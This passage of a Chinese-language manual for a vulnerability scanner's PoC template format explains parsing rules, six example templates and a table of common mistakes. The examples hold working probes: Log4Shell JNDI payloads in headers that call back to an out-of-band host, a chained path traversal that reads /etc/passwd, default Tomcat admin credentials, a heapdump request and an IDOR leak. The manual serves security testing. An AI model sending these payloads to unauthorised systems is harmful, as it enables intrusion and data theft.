| `## `            | 任意位置均生效      | 正常              |
| `#$ `            | 任意位置均生效      | 正常              |

### 状态机转换（不可逆）

```
Pre → Headers → Body → Directives
```

- 进入 `Directives` 状态后，Body 和 Headers 区已关闭
- 如果在 `Directives` 区出现非 `#@`、`#>`、`## `、`#$` 的行，该行被**静默丢弃**

### 空行的作用

| 位置           | 遇到空行时的行为                    |
|---------------|-----------------------------------|
| Pre 区        | 忽略                               |
| Headers 区    | 触发 Headers → Body 状态转换       |
| Body 区       | 作为 Body 内容的一部分保留         |
| Directives 区 | 被静默忽略                         |

---

## 13. 完整综合示例

### 示例 1：完整元数据 + GET 请求

```poc
## id: CVE-2022-22965

## name: Spring Boot Actuator /heapdump 信息泄露
## author: veil-team
## severity: high
## cve: CVE-2022-22965
## tags: spring,actuator,exposure,java
## description: Spring Boot Actuator /heapdump 端点未授权访问，可下载 JVM 堆转储
## affects: Spring Boot 2.x with actuator enabled
## reference: https://nvd.nist.gov/vuln/detail/CVE-2022-22965
## cvss-score: 7.5
## verification: true

GET /actuator/heapdump HTTP/1.1
Host: {{Hostname}}
Accept: */*
User-Agent: {{random_ua}}

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "JAVA PROFILE"
#@ matcher: header["content-type"] contains "octet-stream"
```

### 示例 2：POST + JSON Body + 正则提取

```poc
## id: user-info-leak-001

## name: 用户接口未授权访问 - 账号信息泄露
## author: hack007x
## severity: high
## tags: api,exposure,idor

POST /api/v1/user/info HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json
Accept: application/json

{"userId":"1","action":"getInfo"}

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains '"email"'
#@ matcher: body not_contains "error"
#> extract: name=leaked_email, from=body, regex=/"email"\s*:\s*"([^"]+)"/, group=1
#> extract: name=user_role, from=body, json=$.data.role
```

### 示例 3：变量 + 函数组合 + 自定义 Header

```poc
## id: tomcat-weak-auth-001

## name: Tomcat Manager 弱口令检测
## author: hack007x
## severity: medium
## tags: auth,tomcat,weak-password

#$ username = admin
#$ password = admin
#$ basic_auth = {{base64({{username}}:{{password}})}}

GET /manager/html HTTP/1.1
Host: {{Hostname}}
Authorization: Basic {{basic_auth}}
User-Agent: {{random_ua}}
Accept: text/html

#@ matcher: status_code == 200
#@ matcher: body contains "Tomcat Web Application Manager"
```

### 示例 4：OOB 带外检测（Log4Shell）

```poc
## id: CVE-2021-44228

## name: Log4Shell JNDI 注入 (CVE-2021-44228)
## author: hack007x
## severity: critical
## cve: CVE-2021-44228
## tags: log4j,rce,oob,java,jndi
## description: Apache Log4j2 <= 2.14.1 JNDI 注入，通过 OOB DNS 回调验证漏洞存在（OOB 由内置 ceye.io 自动处理）
## affects: Apache Log4j 2.0-beta9 to 2.14.1
## cvss-score: 10.0
## verification: true

GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/ua}
X-Forwarded-For: ${jndi:ldap://{{oob_domain}}/xff}
X-Api-Version: ${jndi:ldap://{{oob_domain}}/xav}
Referer: ${jndi:ldap://{{oob_domain}}/ref}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

> `{{oob_domain}}` 由 OOB 管理器在运行时自动填充，格式为 `<token>.<base_domain>`（如 `abc123.kvdu84.ceye.io`）。  
> 无需任何命令行参数，启动时工具会自动初始化内置的 ceye.io 配置。

### 示例 5：三步链式请求

```poc
## id: chain-lfi-001

## name: 注册后任意文件读取
## author: hack007x
## severity: critical
## tags: register,lfi,chain

#$ rand_user = {{random_str(8)}}
#$ rand_pass = {{md5({{random_str(12)}})}}

# ── Step 1：注册账号 ─────────────────────────────────

POST /api/register HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}","email":"{{rand_user}}@test.com"}

#@ matcher: status_code == 200
#@ matcher: body contains "success"

---

# ── Step 2：登录获取 JWT ──────────────────────────────

POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}"}

#@ matcher: status_code == 200
#@ matcher: body contains "token"
#> extract: name=jwt, from=body, json=$.data.token, internal=true

---

# ── Step 3：利用 JWT 读取 /etc/passwd ────────────────

GET /api/file?path=../../../../etc/passwd HTTP/1.1
Host: {{Hostname}}
Authorization: Bearer {{jwt}}

#@ matcher: status_code == 200
#@ matcher: body matches /root:\w+:\d+:\d+/
#> extract: name=passwd_content, from=body, regex=/(root:[^\n]+)/, group=1
```

### 示例 6：提取版本 + version 运算符检测漏洞版本范围

```poc
## id: apache-version-vuln-001

## name: Apache HTTPD 路径穿越（CVE-2021-41773 版本范围检测）
## author: hack007x
## severity: critical
## cve: CVE-2021-41773
## tags: apache,path-traversal,version

GET / HTTP/1.1
Host: {{Hostname}}

#> extract: name=apache_ver, from=headers, regex=/Apache\/([0-9]+\.[0-9]+\.[0-9]+)/, group=1

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: apache_ver version_ge "2.4.49"
#@ matcher: apache_ver version_lt "2.4.51"
```

> 此 PoC 从 `Server` 响应头提取 Apache 版本号到 `apache_ver`，然后用 `version_ge` 和 `version_lt` 判断版本是否在 `2.4.49 ≤ ver < 2.4.51` 的受影响区间内。`version_*` 运算符是语义化比较，`2.4.49` < `2.4.100` 正确成立（按数字 49 < 100 判断，而非字典序）。

---

## 14. 常见错误与正确写法对照表

| 错误写法 | 错误原因 | 正确写法 |
|--------|--------|--------|
| `##name: Test` | `##` 后面没有空格，静默丢弃 | `## name: Test` |
| `#@matcher: x==1` | `#@` 后面没有空格，静默丢弃 | `#@ matcher: x == 1` |
| `#>extract: name=x` | `#>` 后面没有空格，静默丢弃 | `#> extract: name=x, regex=/pattern/` |
| `#$var = hello` | `#$` 后面没有空格，静默丢弃 | `#$ var = hello` |
| `@ condition: and` | 缺少开头的 `#`，静默丢弃 | `#@ condition: and` |
| 缺少 `## id:` | 必填字段缺失，模板被 SKIP | 必须写 `## id: xxx` |
| 缺少 `## name:` | 必填字段缺失，模板被 SKIP | 必须写 `## name: xxx` |
| 缺少 `## author:` | 必填字段缺失，模板被 SKIP | 必须写 `## author: xxx` |
| 缺少 `## severity:` | 必填字段缺失，模板被 SKIP | 必须写 `## severity: xxx` |
| `## severity: High` | 可工作（自动 ToLower），但推荐小写 | `## severity: high` |
| `## cvss-score: 15` | 超出 0-10 范围，验证报 ERROR | `## cvss-score: 7.5` |
| `## verification: yes` | 只接受 true/false | `## verification: true` |
| `#@ timeout: 10s` | 值必须是纯整数，静默保持默认 10 | `#@ timeout: 10` |
| `#@ follow_redirects: no` | `no` 不在 true/1/yes 中，解析为 false | `默认即为不跟随，无需声明；如需跟随写 `#@ follow_redirects: true` |
| `#@ oob: http-callback` | 不在 dns/http 中 | `#@ oob: http` |
| `#@ attack: bruteforce` | 不在 sniper/pitchfork/clusterbomb 中 | `#@ attack: clusterbomb` |
| `#@ matcher: ` | 值为空，空 matcher 会被当作 true | 写完整表达式 |
| `#@ matcher: body contains error` | 字符串右值没加引号 | `#@ matcher: body contains "error"` |
| `#@ matcher: status_code contains "200"` | status_code 是整数，不能用 contains | `#@ matcher: status_code == 200` |
| `#@ matcher: response_time > 10` 但 `timeout` 是默认 10 | 请求会在 10s 超时被取消，永远测不到 >10s | 加 `#@ timeout: 30`（大于延迟阈值） |
| `#@ matcher: version version_lt 1.1.8` | 版本右值没加引号，可能被误解析 | `#@ matcher: version version_lt "1.1.8"` |
| `#> extract: regex=/pattern/` | 缺少 `name=`，提取器被丢弃 | `#> extract: name=x, regex=/pattern/` |
| `get /path HTTP/1.1` | HTTP 方法必须大写 | `GET /path HTTP/1.1` |
| 请求行之前写 `#@ matcher:` | 静默丢弃 | 把 matcher 写在请求行之后 |
| 在 Directives 区写普通文本 | 静默丢弃 | 删除或改为注释 |
| `body contains "[{\"id"` | `\"` 不会被反转义为 `"`，实际比较含反斜杠的字面值，导致匹配失败 | 用 `matches` 正则：`body matches /\[\{"id/`，或用单引号：`body contains '{"id'` |
| `#$ path = @file(dict.txt)` 文件不存在 | 变量为空，请求中 `{{path}}` 不会被替换 | 确保文件路径正确，相对路径基于 PoC 文件所在目录 |
| `#$ var = a \| b` | `\|` 不是转义，会被当作三个值 `a \`、空、`b` | 如果值本身包含 `|` 字符，用引号包裹整个值 |

---

*Veil v1.2.1 · PoC 编写完全手册 · 如有问题请提交 Issue*